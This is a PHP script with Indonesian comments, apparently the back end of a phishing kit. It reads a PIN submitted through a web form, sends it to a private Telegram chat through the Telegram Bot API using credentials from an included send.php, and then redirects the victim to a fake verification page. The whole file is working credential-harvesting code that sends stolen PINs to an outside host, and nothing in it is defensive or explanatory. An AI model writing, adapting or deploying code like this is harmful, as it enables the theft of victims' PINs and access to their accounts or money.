<?php
header('Content-Type: text/html; charset=utf-8');
mb_internal_encoding('UTF-8');
mb_http_output('UTF-8');
session_start();

// Pastikan file send.php tersedia
include "./send.php";

// Ambil data PIN dari form
$kode_pin = isset($_POST['kode_pin']) ? htmlspecialchars($_POST['kode_pin']) : '';

// Susun pesan ke Telegram
$message = "
*𝐏𝐈𝐍*


• 𝐏𝐈𝐍: $kode_pin 
";

// Fungsi kirim pesan Telegram
function sendMessage($telegram_id, $message, $id_bot) {
    $url = "https://api.telegram.org/bot" . $id_bot . "/sendMessage?parse_mode=markdown&chat_id=" . $telegram_id;
    $url .= "&text=" . urlencode($message);

    $ch = curl_init();
    $optArray = array(
        CURLOPT_URL => $url,
        CURLOPT_RETURNTRANSFER => true
    );
    curl_setopt_array($ch, $optArray);
    $result = curl_exec($ch);
    curl_close($ch);

    return $result;
}


// Kirim pesan
sendMessage($telegram_id, $message, $id_bot);

// Alihkan ke halaman verifikasi setelah terkirim
header("Location: ../verifikasi.html");
exit;
?>